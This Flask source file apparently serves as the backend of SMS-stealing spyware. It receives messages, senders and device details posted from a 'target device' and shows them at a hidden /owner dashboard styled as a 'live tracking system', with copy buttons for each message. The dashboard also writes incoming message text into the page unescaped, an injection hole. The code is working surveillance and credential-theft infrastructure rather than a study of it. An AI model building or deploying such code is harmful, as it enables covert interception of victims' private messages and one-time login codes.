from flask import Flask, request, jsonify, render_template_string
from datetime import datetime

app = Flask(__name__)

# Data store
sms_logs = []
device_info = {"name": "Connecting...", "battery": "0%"}

HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>SECURE GATEWAY</title>
    <style>
        @import url('https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap');
        
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Share Tech Mono', monospace; }
        body { background: #000; color: #00ff00; min-height: 100vh; padding: 20px; overflow-x: hidden; }
        
        /* Matrix Background */
        #matrix { position: fixed; top: 0; left: 0; width: 100%; height: 100%; z-index: 0; opacity: 0.15; pointer-events: none; }
        
        .container { position: relative; z-index: 1; max-width: 800px; margin: 0 auto; }
        
        .header { text-align: center; margin-bottom: 30px; border-bottom: 1px solid #003300; padding-bottom: 20px; }
        .title { font-size: 32px; font-weight: bold; color: #00ff00; text-shadow: 0 0 15px #00ff00; letter-spacing: 3px; }
        .subtitle { font-size: 12px; color: #008800; letter-spacing: 5px; margin-top: 5px; }

        /* Device Info */
        .info-cards { display: flex; gap: 20px; margin-bottom: 30px; }
        .card { flex: 1; background: rgba(0, 20, 0, 0.8); border: 1px solid #00ff00; padding: 20px; border-radius: 10px; text-align: center; box-shadow: 0 0 20px rgba(0,255,0,0.1); }
        .card h4 { color: #008800; font-size: 12px; margin-bottom: 10px; letter-spacing: 2px; }
        .card p { color: #00ff00; font-size: 22px; font-weight: bold; text-shadow: 0 0 10px #00ff00; }

        /* SMS Area */
        .sms-container { background: rgba(0, 10, 0, 0.9); border: 1px solid #00ff00; border-radius: 10px; padding: 20px; box-shadow: 0 0 30px rgba(0,255,0,0.2); }
        .sms-header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 20px; border-bottom: 1px solid #003300; padding-bottom: 10px; }
        .sms-header h3 { color: #00ff00; font-size: 18px; letter-spacing: 2px; }
        
        .btn { background: transparent; color: #00ff00; border: 1px solid #00ff00; padding: 10px 20px; border-radius: 5px; cursor: pointer; font-weight: bold; transition: 0.3s; font-family: inherit; text-transform: uppercase; }
        .btn:hover { background: #00ff00; color: #000; box-shadow: 0 0 20px #00ff00; }
        .btn:active { transform: scale(0.95); }

        /* SMS List */
        #sms-list { max-height: 500px; overflow-y: auto; padding-right: 5px; }
        
        .sms-item { background: rgba(0, 20, 0, 0.6); border-left: 4px solid #00ff00; padding: 15px; margin-bottom: 15px; border-radius: 0 8px 8px 0; position: relative; animation: fadeIn 0.3s ease; }
        @keyframes fadeIn { from { opacity: 0; transform: translateX(-10px); } to { opacity: 1; transform: translateX(0); } }
        
        .sms-item .time { font-size: 11px; color: #008800; margin-bottom: 5px; }
        .sms-item .sender { font-size: 15px; color: #fff; font-weight: bold; margin-bottom: 8px; }
        .sms-item .message { font-size: 14px; color: #00ff00; line-height: 1.4; word-wrap: break-word; }
        
        .copy-btn { position: absolute; right: 15px; top: 15px; background: transparent; border: 1px solid #00ff00; color: #00ff00; padding: 5px 10px; border-radius: 3px; cursor: pointer; font-size: 11px; transition: 0.3s; font-family: inherit; }
        .copy-btn:hover { background: #00ff00; color: #000; }
        
        .status-dot { display: inline-block; width: 10px; height: 10px; background: #00ff00; border-radius: 50%; margin-right: 5px; box-shadow: 0 0 10px #00ff00; animation: blink 1s infinite; }
        @keyframes blink { 50% { opacity: 0.5; } }

        /* Custom Scrollbar */
        ::-webkit-scrollbar { width: 8px; }
        ::-webkit-scrollbar-track { background: #000; }
        ::-webkit-scrollbar-thumb { background: #003300; border-radius: 4px; }
        ::-webkit-scrollbar-thumb:hover { background: #00ff00; }
    </style>
</head>
<body>

<canvas id="matrix"></canvas>

<div class="container">
    <div class="header">
        <div class="title">SECURE GATEWAY</div>
        <div class="subtitle">LIVE TRACKING SYSTEM</div>
    </div>

    <div class="info-cards">
        <div class="card">
            <h4>TARGET DEVICE</h4>
            <p id="dev-name">Loading...</p>
        </div>
        <div class="card">
            <h4>BATTERY STATUS</h4>
            <p id="dev-battery">0%</p>
        </div>
    </div>

    <div class="sms-container">
        <div class="sms-header">
            <h3><span class="status-dot"></span>INCOMING MESSAGES</h3>
            <button class="btn" onclick="fetchData(true)">REFRESH DATA</button>
        </div>
        <div id="sms-list">
            <p style="text-align:center; color:#008800; padding:20px;">Waiting for SMS...</p>
        </div>
    </div>
</div>

<script>
// Matrix Animation
const canvas = document.getElementById('matrix');
const ctx = canvas.getContext('2d');
canvas.width = window.innerWidth;
canvas.height = window.innerHeight;
const chars = '0123456789ABCDEF';
const drops = Array(Math.floor(canvas.width/14)).fill(1);

setInterval(() => {
    ctx.fillStyle = 'rgba(0, 0, 0, 0.05)';
    ctx.fillRect(0, 0, canvas.width, canvas.height);
    ctx.fillStyle = '#00ff00';
    ctx.font = '14px monospace';
    for (let i = 0; i < drops.length; i++) {
        ctx.fillText(chars[Math.floor(Math.random()*chars.length)], i*14, drops[i]*14);
        if (drops[i]*14 > canvas.height && Math.random() > 0.975) drops[i] = 0;
        drops[i]++;
    }
}, 50);

// Copy Function
function copyText(text, btn) {
    navigator.clipboard.writeText(text).then(() => {
        btn.innerText = "COPIED";
        btn.style.background = "#00ff00";
        btn.style.color = "#000";
        setTimeout(() => {
            btn.innerText = "COPY";
            btn.style.background = "transparent";
            btn.style.color = "#00ff00";
        }, 1500);
    });
}

// Fetch Data Function
function fetchData(manual = false) {
    const refreshBtn = document.querySelector('.btn');
    if (manual) {
        refreshBtn.innerText = "LOADING...";
        refreshBtn.disabled = true;
    }

    fetch('/api/get_data')
    .then(res => res.json())
    .then(data => {
        // Update Device Info
        document.getElementById('dev-name').innerText = data.device.name;
        document.getElementById('dev-battery').innerText = data.device.battery;

        // Update SMS List
        const list = document.getElementById('sms-list');
        
        if (data.sms.length === 0) {
            list.innerHTML = '<p style="text-align:center; color:#008800; padding:20px;">Waiting for SMS...</p>';
        } else {
            list.innerHTML = '';
            data.sms.forEach(sms => {
                // Text me se single quote hata rahe hain taaki JS break na ho
                const safeMsg = sms.message.replace(/'/g, "\\'").replace(/"/g, '&quot;');
                list.innerHTML += `
                    <div class="sms-item">
                        <button class="copy-btn" onclick="copyText('${safeMsg}', this)">COPY</button>
                        <div class="time">${sms.time}</div>
                        <div class="sender">${sms.sender}</div>
                        <div class="message">${sms.message}</div>
                    </div>
                `;
            });
        }

        if (manual) {
            refreshBtn.innerText = "REFRESH DATA";
            refreshBtn.disabled = false;
        }
    })
    .catch(err => {
        console.error(err);
        if (manual) {
            refreshBtn.innerText = "ERROR";
            setTimeout(() => refreshBtn.innerText = "REFRESH DATA", 2000);
            refreshBtn.disabled = false;
        }
    });
}

// Auto Refresh every 2 seconds
fetchData();
setInterval(() => fetchData(false), 2000);
</script>
</body>
</html>
"""

# ================== ROUTES ==================
@app.route('/')
def home():
    return "<h1 style='color:#00ff00; text-align:center; margin-top:20%; background:#000; height:100vh; font-family:monospace;'>ACCESS RESTRICTED</h1>"

@app.route('/owner')
def owner():
    return render_template_string(HTML_TEMPLATE)

@app.route('/api/send_sms', methods=['POST'])
def receive_sms():
    data = request.json
    global device_info
    if data:
        if data.get('device_name'):
            device_info["name"] = data['device_name']
        if data.get('battery'):
            device_info["battery"] = f"{data['battery']}%"
        
        if data.get('message'):
            sms_logs.append({
                "sender": data.get('sender', 'Unknown'),
                "message": data.get('message', ''),
                "time": datetime.now().strftime("%H:%M:%S")
            })
            if len(sms_logs) > 50: 
                sms_logs.pop(0)
    return jsonify({"status": "ok"})

@app.route('/api/get_data')
def get_data():
    return jsonify({"sms": sms_logs[::-1], "device": device_info})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=10000)
